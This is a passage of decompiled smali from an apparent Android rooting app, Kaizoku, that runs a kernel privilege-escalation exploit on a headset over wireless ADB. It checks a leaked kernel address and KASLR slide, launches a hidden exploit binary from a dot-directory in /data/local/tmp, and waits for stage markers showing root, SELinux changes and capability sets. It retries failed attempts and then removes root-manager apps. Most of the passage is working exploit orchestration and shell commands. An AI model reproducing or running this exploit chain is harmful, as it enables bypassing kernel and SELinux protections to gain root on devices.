    invoke-static {v3, v4}, Lcom/kaizo/lol/Rooter;->hex(J)Ljava/lang/String;

    move-result-object v3

    invoke-static {v11, v12}, Lcom/kaizo/lol/Rooter;->hex(J)Ljava/lang/String;

    move-result-object v4

    new-instance v10, Ljava/lang/StringBuilder;

    invoke-direct {v10}, Ljava/lang/StringBuilder;-><init>()V

    const-string v13, "  fresh WARN at "

    invoke-virtual {v10, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v10

    invoke-virtual {v10, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v10, ", x28="

    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v3, ", slide="

    invoke-virtual {v0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 348
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v3

    sub-long/2addr v3, v15

    invoke-static {v3, v4}, Lcom/kaizo/lol/Rooter;->secs(J)Ljava/lang/String;

    move-result-object v0

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    const-string v4, "  Probe took "

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 350
    invoke-static {v1, v7}, Lcom/kaizo/lol/Rooter;->setBootMarker(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 353
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v3

    .line 354
    const-string v0, "== Running the exploit =="

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V
    :try_end_5
    .catch Ljava/io/IOException; {:try_start_5 .. :try_end_5} :catch_4

    .line 357
    const/16 v10, 0x4e20

    if-eqz v5, :cond_5

    .line 359
    :try_start_6
    const-string v0, "input keyevent 223\nsleep 2\n"

    invoke-static {v0, v10}, Lcom/kaizo/lol/Rooter;->adb(Ljava/lang/String;I)Lcom/trinadhthatakula/wadb/WadbShellResult;

    move-result-object v0

    invoke-static {v0}, Lcom/kaizo/lol/Rooter;->combined(Lcom/trinadhthatakula/wadb/WadbShellResult;)Ljava/lang/String;

    .line 360
    const-string v0, "  Display put to sleep for the exploit."

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V
    :try_end_6
    .catch Ljava/io/IOException; {:try_start_6 .. :try_end_6} :catch_0

    .line 363
    goto :goto_2

    .line 361
    :catch_0
    move-exception v0

    .line 362
    :try_start_7
    invoke-static {v0}, Lcom/kaizo/lol/Rooter;->text(Ljava/lang/Throwable;)Ljava/lang/String;

    move-result-object v0

    new-instance v13, Ljava/lang/StringBuilder;

    invoke-direct {v13}, Ljava/lang/StringBuilder;-><init>()V

    const-string v14, "  Could not put the display to sleep: "

    invoke-virtual {v13, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v13

    invoke-virtual {v13, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V
    :try_end_7
    .catch Ljava/io/IOException; {:try_start_7 .. :try_end_7} :catch_1

    goto :goto_2

    .line 407
    :catch_1
    move-exception v0

    move-object v3, v0

    move-object/from16 v14, v19

    goto/16 :goto_b

    .line 368
    :cond_5
    :goto_2
    :try_start_8
    iget-object v0, v9, Lcom/kaizo/lol/Profile;->args:Ljava/lang/String;

    .line 370
    invoke-static {v11, v12}, Ljava/lang/Long;->toHexString(J)Ljava/lang/String;

    move-result-object v13

    new-instance v14, Ljava/lang/StringBuilder;

    invoke-direct {v14}, Ljava/lang/StringBuilder;-><init>()V

    const-string v15, "cd /data/local/tmp/.sx7k || exit 1\nrm -f /data/local/tmp/.sx7k/sxexp\nsetsid sh -c \'./sxr "

    invoke-virtual {v14, v15}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v14

    invoke-virtual {v14, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0
    :try_end_8
    .catch Ljava/io/IOException; {:try_start_8 .. :try_end_8} :catch_4

    move-object/from16 v14, v19

    :try_start_9
    invoke-virtual {v0, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v13, " >/data/local/tmp/.sx7k/sxexp 2>&1; echo EXPLOIT_RC=$? >>/data/local/tmp/.sx7k/sxexp\' >/dev/null 2>&1 </dev/null &\necho EXPLOIT_STARTED=$!\n"

    invoke-virtual {v0, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0
    :try_end_9
    .catch Ljava/io/IOException; {:try_start_9 .. :try_end_9} :catch_9

    .line 375
    :try_start_a
    invoke-static {v0, v10}, Lcom/kaizo/lol/Rooter;->adb(Ljava/lang/String;I)Lcom/trinadhthatakula/wadb/WadbShellResult;

    move-result-object v0

    invoke-static {v0}, Lcom/kaizo/lol/Rooter;->combined(Lcom/trinadhthatakula/wadb/WadbShellResult;)Ljava/lang/String;

    move-result-object v0
    :try_end_a
    .catch Ljava/io/IOException; {:try_start_a .. :try_end_a} :catch_3

    .line 378
    nop

    .line 379
    :try_start_b
    const-string v10, "EXPLOIT_STARTED="

    invoke-virtual {v0, v10}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v10

    if-eqz v10, :cond_a

    .line 382
    const-string v0, "  Exploit started. This can take from a few seconds to a few minutes."

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 383
    if-eqz v5, :cond_6

    const-string v0, "  Keep Kaizoku open. The display is asleep for the exploit."

    goto :goto_3

    .line 384
    :cond_6
    const-string v0, "  Keep Kaizoku open and the headset awake."

    .line 383
    :goto_3
    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V
    :try_end_b
    .catch Ljava/io/IOException; {:try_start_b .. :try_end_b} :catch_9

    .line 386
    nop

    .line 391
    if-eqz v5, :cond_7

    :try_start_c
    const-string v0, "input keyevent 224 >/dev/null 2>&1\n"

    goto :goto_4

    .line 395
    :catch_2
    move-exception v0

    goto :goto_5

    .line 391
    :cond_7
    move-object v0, v8

    :goto_4
    new-instance v10, Ljava/lang/StringBuilder;

    invoke-direct {v10}, Ljava/lang/StringBuilder;-><init>()V

    const-string v13, "timeout 900 sh -c \'while ! grep -q ROOT_BRIDGE_DONE /data/local/tmp/.sx7k/sxexp 2>/dev/null && ! grep -q EXPLOIT_RC /data/local/tmp/.sx7k/sxexp 2>/dev/null; do sleep 0.2; done\'\n"

    invoke-virtual {v10, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v10

    invoke-virtual {v10, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v10, "grep -E \'^(KASLR_LOGCAT|KASLR slide=|STAGE1_HIT|STAGE1_LEAK|STAGE2_PREP_HIT|STAGE2_FINAL_ARMED|STAGE2_FINAL_HIT|ROOT_RESULT|===== groot payload bridge =====|GROOT_BRIDGE_START|BRIDGE_PID=|uid=0\\(root\\)|BRIDGE_ENFORCE_RAW=|BRIDGE_ENFORCE_AFTER_RAW=|BRIDGE_GETENFORCE=|BRIDGE_GETENFORCE_AFTER=|BRIDGE_CONTEXT=|SESSION_RC=|HIDE_RC=|CapInh:|CapPrm:|CapEff:|CapBnd:|CapAmb:|GROOT_BRIDGE_DONE|EXPLOIT_RC=)\' /data/local/tmp/.sx7k/sxexp 2>/dev/null\necho WAIT_DONE\n"

    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    .line 394
    const v10, 0x975e0

    invoke-static {v0, v10}, Lcom/kaizo/lol/Rooter;->adb(Ljava/lang/String;I)Lcom/trinadhthatakula/wadb/WadbShellResult;

    move-result-object v0

    invoke-static {v0}, Lcom/kaizo/lol/Rooter;->combined(Lcom/trinadhthatakula/wadb/WadbShellResult;)Ljava/lang/String;

    move-result-object v0
    :try_end_c
    .catch Ljava/io/IOException; {:try_start_c .. :try_end_c} :catch_2

    .line 397
    goto :goto_6

    .line 396
    :goto_5
    :try_start_d
    invoke-static {v0}, Lcom/kaizo/lol/Rooter;->text(Ljava/lang/Throwable;)Ljava/lang/String;

    move-result-object v0

    new-instance v10, Ljava/lang/StringBuilder;

    invoke-direct {v10}, Ljava/lang/StringBuilder;-><init>()V

    const-string v13, "  ADB link dropped while the exploit ran: "

    invoke-virtual {v10, v13}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v10

    invoke-virtual {v10, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    const/4 v0, 0x0

    .line 398
    :goto_6
    if-eqz v0, :cond_8

    const-string v10, "GROOT_BRIDGE_DONE"

    invoke-virtual {v0, v10}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v10

    if-nez v10, :cond_9

    .line 399
    :cond_8
    const-string v0, "  Reconnecting to the headset to read the result..."

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 400
    invoke-static/range {p1 .. p1}, Lcom/kaizo/lol/Rooter;->waitForFinish(Lcom/kaizo/lol/Rooter$Listener;)Ljava/lang/String;

    move-result-object v0

    .line 402
    :cond_9
    invoke-static {v5}, Lcom/kaizo/lol/Rooter;->wakeDisplay(Z)V

    .line 403
    invoke-static {v0, v11, v12}, Lcom/kaizo/lol/Rooter;->checkProof(Ljava/lang/String;J)V

    .line 404
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v10

    sub-long/2addr v10, v3

    invoke-static {v10, v11}, Lcom/kaizo/lol/Rooter;->secs(J)Ljava/lang/String;

    move-result-object v0

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    const-string v4, "  Exploit and root script took "

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 405
    nop

    .line 406
    const/4 v11, 0x0

    goto/16 :goto_c

    .line 380
    :cond_a
    new-instance v3, Ljava/io/IOException;

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v3, v0}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v3

    .line 376
    :catch_3
    move-exception v0

    .line 377
    new-instance v3, Ljava/io/IOException;

    invoke-static {v0}, Lcom/kaizo/lol/Rooter;->text(Ljava/lang/Throwable;)Ljava/lang/String;

    move-result-object v0

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v4, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v3, v0}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v3

    .line 344
    :cond_b
    move-object/from16 v14, v19

    goto :goto_7

    .line 407
    :catch_4
    move-exception v0

    move-object/from16 v14, v19

    goto/16 :goto_a

    .line 344
    :cond_c
    move-object/from16 v18, v14

    move-object v14, v13

    .line 345
    :goto_7
    new-instance v0, Ljava/io/IOException;

    invoke-static {v11, v12}, Lcom/kaizo/lol/Rooter;->hex(J)Ljava/lang/String;

    move-result-object v3

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    const-string v11, "The slide is not plausible ("

    invoke-virtual {v4, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-direct {v0, v3}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v0

    .line 342
    :cond_d
    move-object/from16 v18, v14

    move-object v14, v13

    new-instance v0, Ljava/io/IOException;

    invoke-static {v11, v12}, Lcom/kaizo/lol/Rooter;->hex(J)Ljava/lang/String;

    move-result-object v3

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    const-string v11, "The slide is not 2 MiB aligned ("

    invoke-virtual {v4, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-direct {v0, v3}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v0

    .line 338
    :cond_e
    move-object/from16 v18, v14

    move-object v14, v13

    new-instance v0, Ljava/io/IOException;

    const-string v3, "The probe\'s x28 is below static _ctype."

    invoke-direct {v0, v3}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v0
    :try_end_d
    .catch Ljava/io/IOException; {:try_start_d .. :try_end_d} :catch_9

    .line 407
    :catch_5
    move-exception v0

    move-object/from16 v18, v14

    move-object v14, v13

    goto/16 :goto_a

    .line 330
    :cond_f
    move/from16 v20, v12

    move-object/from16 v18, v14

    move-object v14, v13

    :try_start_e
    new-instance v3, Ljava/io/IOException;

    iget-object v0, v0, Lcom/kaizo/lol/Rooter$Warn;->stamp:Ljava/lang/String;

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    const-string v12, "The newest probe WARN ("

    invoke-virtual {v4, v12}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v4, ") is older than this probe ("

    invoke-virtual {v0, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v3, v0}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v3

    .line 326
    :cond_10
    move/from16 v20, v12

    move-object/from16 v18, v14

    move-object v14, v13

    goto :goto_8

    .line 334
    :catch_6
    move-exception v0

    move/from16 v20, v12

    move-object/from16 v18, v14

    move-object v14, v13

    goto :goto_9

    .line 326
    :cond_11
    move/from16 v20, v12

    move-object/from16 v18, v14

    move-object v14, v4

    .line 327
    :goto_8
    new-instance v3, Ljava/io/IOException;

    iget v0, v0, Lcom/kaizo/lol/Rooter$Warn;->blocks:I

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    const-string v11, "The filter probe produced no fresh process_preds+0x6c8 WARN (blocks="

    invoke-virtual {v4, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v3, v0}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v3

    .line 318
    :cond_12
    move-object/from16 v17, v3

    move/from16 v20, v12

    move-object/from16 v18, v14

    move-object v14, v4

    new-instance v0, Ljava/io/IOException;

    const-string v3, "Could not read the probe start time."

    invoke-direct {v0, v3}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v0

    .line 314
    :cond_13
    move-object/from16 v17, v3

    move/from16 v20, v12

    move-object/from16 v18, v14

    move-object v14, v4

    new-instance v0, Ljava/io/IOException;

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    const-string v4, "The filter probe did not exit cleanly (FILTERPROBE_RC="

    invoke-virtual {v3, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v3

    invoke-virtual {v3}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v3

    invoke-direct {v0, v3}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v0
    :try_end_e
    .catch Ljava/io/IOException; {:try_start_e .. :try_end_e} :catch_7

    .line 334
    :catch_7
    move-exception v0

    goto :goto_9

    :catch_8
    move-exception v0

    move-object/from16 v17, v3

    move/from16 v20, v12

    move-object/from16 v18, v14

    move-object v14, v4

    .line 335
    :goto_9
    :try_start_f
    new-instance v3, Ljava/io/IOException;

    invoke-static {v0}, Lcom/kaizo/lol/Rooter;->text(Ljava/lang/Throwable;)Ljava/lang/String;

    move-result-object v0

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    const-string v10, "Lost the ADB shell during the filter probe: "

    invoke-virtual {v4, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v3, v0}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v3
    :try_end_f
    .catch Ljava/io/IOException; {:try_start_f .. :try_end_f} :catch_9

    .line 407
    :catch_9
    move-exception v0

    goto :goto_a

    :catch_a
    move-exception v0

    move-object/from16 v17, v3

    move/from16 v20, v12

    move-object/from16 v18, v14

    move-object v14, v4

    :goto_a
    move-object v3, v0

    .line 408
    :goto_b
    nop

    .line 409
    invoke-static {v5}, Lcom/kaizo/lol/Rooter;->wakeDisplay(Z)V

    .line 410
    invoke-static {v3}, Lcom/kaizo/lol/Rooter;->text(Ljava/lang/Throwable;)Ljava/lang/String;

    move-result-object v0

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    const-string v10, "  Attempt "

    invoke-virtual {v4, v10}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    move/from16 v10, v20

    invoke-virtual {v4, v10}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    move-result-object v4

    const-string v11, " failed: "

    invoke-virtual {v4, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 413
    :try_start_10
    invoke-static {}, Lcom/kaizo/lol/Rooter;->precheck()Ljava/lang/String;

    move-result-object v0
    :try_end_10
    .catch Ljava/io/IOException; {:try_start_10 .. :try_end_10} :catch_b

    .line 416
    nop

    .line 417
    invoke-static {v0}, Lcom/kaizo/lol/Rooter;->markers(Ljava/lang/String;)Ljava/util/Map;

    move-result-object v4

    .line 418
    invoke-static {v4}, Lcom/kaizo/lol/Rooter;->rootActive(Ljava/util/Map;)Z

    move-result v11

    if-eqz v11, :cond_14

    .line 420
    nop

    .line 421
    const/4 v11, 0x0

    goto :goto_c

    .line 423
    :cond_14
    invoke-static {v0, v4, v7}, Lcom/kaizo/lol/Rooter;->retryBlock(Ljava/lang/String;Ljava/util/Map;Ljava/lang/String;)Ljava/lang/String;

    move-result-object v0

    .line 424
    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v4

    if-eqz v4, :cond_16

    .line 427
    const/4 v4, 0x5

    if-lt v10, v4, :cond_15

    .line 428
    move-object v11, v3

    goto :goto_c

    .line 430
    :cond_15
    const-string v0, "  The headset is still clean. Kaizoku will try again without a restart."

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 291
    add-int/lit8 v12, v10, 0x1

    move-object v0, v3

    move-object v4, v14

    move-object/from16 v3, v17

    move-object/from16 v14, v18

    const/4 v10, 0x1

    goto/16 :goto_1

    .line 425
    :cond_16
    new-instance v1, Ljava/io/IOException;

    invoke-static {v3}, Lcom/kaizo/lol/Rooter;->text(Ljava/lang/Throwable;)Ljava/lang/String;

    move-result-object v2

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v3, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2, v14}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-direct {v1, v0}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v1

    .line 414
    :catch_b
    move-exception v0

    move-object v1, v0

    .line 415
    new-instance v0, Ljava/io/IOException;

    invoke-static {v3}, Lcom/kaizo/lol/Rooter;->text(Ljava/lang/Throwable;)Ljava/lang/String;

    move-result-object v2

    invoke-static {v1}, Lcom/kaizo/lol/Rooter;->text(Ljava/lang/Throwable;)Ljava/lang/String;

    move-result-object v1

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-direct {v3}, Ljava/lang/StringBuilder;-><init>()V

    invoke-virtual {v3, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    const-string v3, " Could not check the headset after the try: "

    invoke-virtual {v2, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v2

    invoke-virtual {v2, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-direct {v0, v1}, Ljava/io/IOException;-><init>(Ljava/lang/String;)V

    throw v0

    .line 291
    :cond_17
    move-object/from16 v18, v14

    move-object v11, v0

    .line 433
    :goto_c
    if-nez v11, :cond_19

    .line 441
    const-string v0, "== Removing root manager apps =="

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 442
    invoke-static/range {p1 .. p1}, Lcom/kaizo/lol/Rooter;->purgeManagers(Lcom/kaizo/lol/Rooter$Listener;)V

    .line 445
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v2

    .line 446
    const-string v0, "== Checking root and the built-in KumperSU runtime =="

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 447
    invoke-static {v7, v9}, Lcom/kaizo/lol/Rooter;->verify(Ljava/lang/String;Lcom/kaizo/lol/Profile;)V

    .line 448
    sget-object v0, Lcom/kaizo/lol/Rooter;->leftover:Ljava/lang/String;

    invoke-virtual {v0}, Ljava/lang/String;->isEmpty()Z

    move-result v0

    if-nez v0, :cond_18

    .line 449
    sget-object v0, Lcom/kaizo/lol/Rooter;->leftover:Ljava/lang/String;

    new-instance v4, Ljava/lang/StringBuilder;

    invoke-direct {v4}, Ljava/lang/StringBuilder;-><init>()V

    const-string v5, "  WARNING: root manager apps could not be removed: "

    invoke-virtual {v4, v5}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v4

    invoke-virtual {v4, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v1, v0}, Lcom/kaizo/lol/Rooter;->note(Lcom/kaizo/lol/Rooter$Listener;Ljava/lang/String;)V

    .line 451
    :cond_18
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    move-result-wide v4

    sub-long/2addr v4, v2

